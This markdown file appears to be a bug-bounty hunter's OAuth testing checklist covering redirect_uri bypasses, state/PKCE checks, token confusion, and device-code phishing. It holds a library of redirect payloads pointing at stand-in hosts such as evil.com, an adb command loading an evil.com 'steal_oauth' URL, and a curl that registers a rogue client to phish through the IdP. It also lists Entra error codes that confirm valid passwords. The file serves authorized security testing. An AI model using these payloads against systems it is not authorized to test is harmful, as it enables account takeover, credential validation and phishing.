# OAuth — Coverage Checklist

Use this during P3 breadth-first passes. See skills/hunt-oauth.md for the full playbook.

## Entry points to check
- [ ] Every `redirect_uri` / `post_logout_redirect_uri` parameter in the authorization request
- [ ] `state` parameter presence and binding (CSRF protection on the OAuth flow itself)
- [ ] Account-linking flow (link a social/SSO account to an existing account)
- [ ] Scope parameter — check if requesting a broader scope than the UI offers is honored
- [ ] Token exchange endpoint (`/token`) — client secret handling, PKCE enforcement

## Quick tests
- [ ] `redirect_uri` bypass variants: subdomain, path-suffix, open-redirect-on-allowlisted-host
      chain, `redirect_uri=https://target.com.attacker.test`
- [ ] Remove or reuse `state` — check if the flow still completes (CSRF on login/link)
- [ ] Account-linking CSRF: initiate the link flow as attacker, deliver the callback URL to victim
- [ ] PKCE downgrade: omit `code_verifier`/`code_challenge` and see if the authorization code is
      still exchangeable
- [ ] Authorization-code reuse: exchange the same code twice

## Red flags that mean "stop and go deep"
- [ ] `redirect_uri` allowlist uses a loose match (substring/prefix) instead of exact match
- [ ] `state` is accepted as optional / not validated against the session that initiated the flow
- [ ] Authorization code works without PKCE verifier on a public (non-confidential) client

## Known false-positive shapes (see memory/FALSE_POSITIVE_DB.md for details)
- `redirect_uri` bypass candidate that's actually rejected because the IdP does exact-match
  validation and only the ALLOWED values were ever tested loosely by mistake (confirm exact bytes)
- Missing `state` on a flow that has no meaningful state-changing side effect if CSRF'd (e.g. a
  read-only "view your linked accounts" page, not an actual account-link action)

## Additions distilled from skills2 + writeups corpus -- 2026-11-09

> Source: skills2/hunt-oauth (22 reports), skills2/okta-attack, skills2/m365-entra-attack.
> See also `okta-attack.md`, `m365-entra.md` for IdP-specific enterprise SSO attack chains.

### redirect_uri bypass payload library
```
https://evil.com#legit.com                                  # fragment confusion
https://legit.com.evil.com                                  # subdomain extension
https://legit.com@evil.com                                  # userinfo delimiter (WHATWG: before first / after ://)
https://legit.com/oauth/callback/../../redirect?url=evil.com # path traversal
?redirect_uri=https://legit.com/cb&redirect_uri=evil.com/cb  # parameter pollution
https://legit.com%2F@evil.com                                # encoded slash
https://oauth.šemrush.com/cb  (punycode xn--emrush-9jb.com)   # IDN-homograph (H1 #861940, Semrush)
```
**Critical browser-vs-server parsing rule** (verified live, PortSwigger-class finding): a server
`startswith()`/substring check passing does NOT mean the browser navigates there. WHATWG URL parsing
does userinfo (`@`) parsing ONLY in the authority section — before the first `/` after `://`. Prefix
`https://acme.example` (no trailing slash) + `https://acme.example@evil.com/cb` → browser goes to evil.com
(exploitable). Same prefix WITH trailing slash + `https://acme.example/@evil.com/cb` → browser STAYS on
acme.example (the `@` is now path, not exploitable) — **always headless-browser-verify the final
navigation (Playwright/Puppeteer) before writing an OAuth redirect_uri finding as an ATO chain.**

### State / nonce / PKCE checks
- Remove `state` entirely — does the flow still complete? Check validated server-side vs client-JS-only.
- Fixed/predictable `state` reused across sessions → CSRF-to-account-link.
- PKCE: omit `code_verifier`/`code_challenge` — if code still exchangeable, PKCE not enforced for that client
  (legacy/mobile clients often exempt).
- Nonce captured from one flow replayed in another; check if validated post-exchange or only pre-exchange.

### Cross-client / cross-audience token confusion
```bash
# Token minted for client A replayed against client B's API (no audience/aud check)
curl https://api.app-b.com/admin -H "Authorization: Bearer $TOKEN_FROM_CLIENT_A"
```
Disclosed: Grammarly/Vidio/Bukalapak "Pass-The-Token" — FB token issued for attacker's own app, replayed
to RP login API, RP calls FB `/me` with that token, finds victim's email, issues victim session (never
validates `aud`/`app_id`). ~1B accounts exposed across 3 sites (2023). Also Microsoft "nOAuth": Azure AD
multi-tenant RPs keying on the mutable, unverified `email` claim — attacker sets their own Azure AD profile
`mail` to victim's address, logs in via "Login with Microsoft" → instant ATO.

### Referrer / postMessage token leakage
Token/code in URL fragment + callback page fires analytics/CDN/social-share request → full URL leaks via
`Referer`. Rockstar Games pattern: language-switcher on the OAuth callback page leaked `access_token` via
Referer to analytics. Also check `window.postMessage` receivers on the callback page accepting any
`*.target.com` origin (wildcard/permissive match) — Zoom "dirty dancing" ATO ($15,000): `response_mode=web_message`
+ lax postMessage origin check + no state binding → code interception.

### Mobile deep-link / webview OAuth
```bash
adb shell am start -a android.intent.action.VIEW -d "target-app://push_notification_webview?url=https://evil.com/steal_oauth"
```
Webview wrappers for push-notification flows that load an arbitrary `url` param without origin validation
→ attacker URL loads in-app → initiates its own OAuth flow → captures token under attacker control.
PayPal/Venmo-pattern: full ATO on a payments platform via this exact chain.

### OIDC dynamic client registration abuse
```bash
curl -X POST https://idp/connect/register -H "Content-Type: application/json" \
  -d '{"client_name":"legit-app","redirect_uris":["https://attacker/cb"]}'
```
If `registration_endpoint` from `.well-known/openid-configuration` is open/unauthenticated, register a
rogue client with an attacker redirect_uri, then phish using the IdP's own legitimate authorize flow.

### Enterprise IdP-specific notes (Okta / Entra) — see dedicated files for full attack chains
- **Okta**: AADSTS-style status codes don't apply; watch `MFA_REQUIRED` / `PASSWORD_EXPIRED` in `/api/v1/authn`
  responses — both mean the password is VALID. SAML SP metadata per-app at `/app/<app_id>/sso/saml/metadata`
  — check `AuthnRequestsSigned="false"` / `WantAssertionsSigned="false"`.
- **Entra/M365**: AADSTS53003/50076/50079/50158/530003 all mean **the password is correct** (Conditional
  Access / MFA blocked token issuance AFTER successful credential validation) — document as confirmed-valid
  even without a token. CRITICAL parsing trap: the AADSTS50076 error body contains a literal `"access_token"`
  substring inside the `claims` challenge JSON — never substring-match OAuth/error bodies, always `json.loads`
  then check the parsed dict key.

### Related real-world writeups (from writeups/index.md)
- `authentication-bypass-authentication-bypass-on-airbnb-via-oauth-tokens-theft.md` — OAuth token theft → auth bypass
- `authentication-bypass-flickr-oauth-misconfiguration.md`
- `authentication-bypass-oauth-authentication-bypass-on-airbnb-acquistion-using-wie*.md` — 1-char open redirect chained into OAuth bypass
- `cross-site-scripting-xss-facebooks-moves-oauth-xss.md`
- `stealing-access-token-steal-google-oauth-in-microsoft.md`
- `stealing-access-token-steal-oculus-nonce-and-oauth-flow-bypass.md`

### Sources
skills2/hunt-oauth/SKILL.md, skills2/okta-attack/SKILL.md, skills2/m365-entra-attack/SKILL.md, writeups/index.md

## Trending technique additions -- 2026-11-09 -- web research

### Device code phishing (RFC 8628) — the dominant active OAuth attack class of 2026
Not covered above at all — this is a DIFFERENT flow from the authorization-code/implicit grants already
documented (redirect_uri bypass, PKCE downgrade, cross-client confusion). The OAuth 2.0 **device
authorization grant** (for input-constrained devices: smart TVs, CLI tools) has become the single
biggest OAuth-abuse vector in 2026, growing 37.5x year-over-year per Push Security, driven by
phishing-as-a-service kits ("EvilTokens", "Greatness") that have hit 340+ Microsoft 365 organizations.

**How the abuse works (social-engineering + protocol legitimacy, not a code-level bug):**
1. Attacker initiates a device-code flow against the real IdP (Microsoft/Google/Okta) and gets a real
   `user_code` + `verification_uri`.
2. Attacker phishes the victim (email, Teams/Slack message, fake "verify your device" prompt) into
   visiting the LEGITIMATE verification URL and entering the code.
3. Victim authenticates with their OWN credentials + MFA (which is why this bypasses MFA — the victim
   completes a real, fully-compliant auth ceremony) — the device code then resolves to a valid access/
   refresh token that the ATTACKER's polling client receives, not the victim.
4. A variant (tracked by Volexity) abuses the Microsoft VS Code OAuth flow specifically rather than the
   generic device endpoint.

**What to test as a bug-bounty hunter (this is testable without social engineering):**
- Does the target's OAuth/OIDC server expose `device_authorization_endpoint` in
  `.well-known/openid-configuration`? If so, is the device-code grant actually needed for any real client,
  or is it enabled by default with no client restriction (any registered client can request it)?
- Is there ANY rate-limiting / anomaly-detection on device-code polling, or on the number of outstanding
  unclaimed device codes per client/IP?
- Does the verification page show ANY context about what's requesting access (client name, requested
  scopes) before the user approves — or is it a bare code-entry field that gives no signal to a victim
  that something is wrong?
- Can a `user_code` be guessed/brute-forced (check code length/charset/expiry — RFC 8628 recommends short
  expiry and rate-limited verification attempts; many real deployments get this wrong)?
- Report angle: if device-code grant is enabled without client vetting, rate limiting, or verification-page
  context, that's a legitimate low-friction-ATO-enablement finding even though the "exploit" requires a
  phishing step — frame it as "insufficient technical mitigation against a now-mainstream attack class,"
  not as a code vulnerability.
- Mitigation reference (useful for an impact-statement): Entra Conditional Access can block the device
  code flow entirely; cite this to show the control the client is missing.

Sources: [OAuth Device Code Phishing: 37x Surge in Enterprise ATO](https://labs.cloudsecurityalliance.org/research/csa-research-note-oauth-device-code-phishing-surge-20260405/), [OAuth Device Code Phishing Hits 340+ Microsoft 365 Organizations](https://labs.cloudsecurityalliance.org/research/csa-research-note-oauth-device-code-phishing-m365-20260325-c/), [Device code phishing: it's phishing with dynamite — Okta](https://www.okta.com/blog/threat-intelligence/device-code-phishing--it-s-phishing-with-dynamite/) — accessed 2026-11-09. No new CIBA-specific or PKCE-breaking attack found in this research pass — PKCE remains a defense, not a target; if a future pass finds CIBA-specific research, add it separately.

A dedicated deeper-dive file, `memory/targets/oauth-device-code-phishing.md`, also exists with
additional tenant-policy-misconfiguration testing angles for program/bug-bounty context — treat
the two files as complementary, not duplicates.
